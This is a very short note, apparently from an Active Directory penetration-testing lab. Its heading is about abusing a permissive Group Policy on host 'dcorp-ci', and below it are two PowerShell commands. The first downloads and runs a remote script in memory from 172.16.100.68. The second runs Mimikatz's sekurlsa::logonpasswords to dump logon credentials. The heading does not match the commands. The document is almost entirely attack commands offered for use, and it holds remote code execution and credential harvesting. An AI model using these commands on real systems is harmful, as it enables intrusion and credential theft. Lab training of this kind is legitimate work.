**Abuse an overly permissive Group Policy to add studentx to the local administrators group on dcorp-ci**

```
iex (iwr http://172.16.100.68/Invoke-TheKatz.ps1 -UseBasicParsing)
Invoke-Mimikatz -Command "sekurlsa::logonpasswords"
```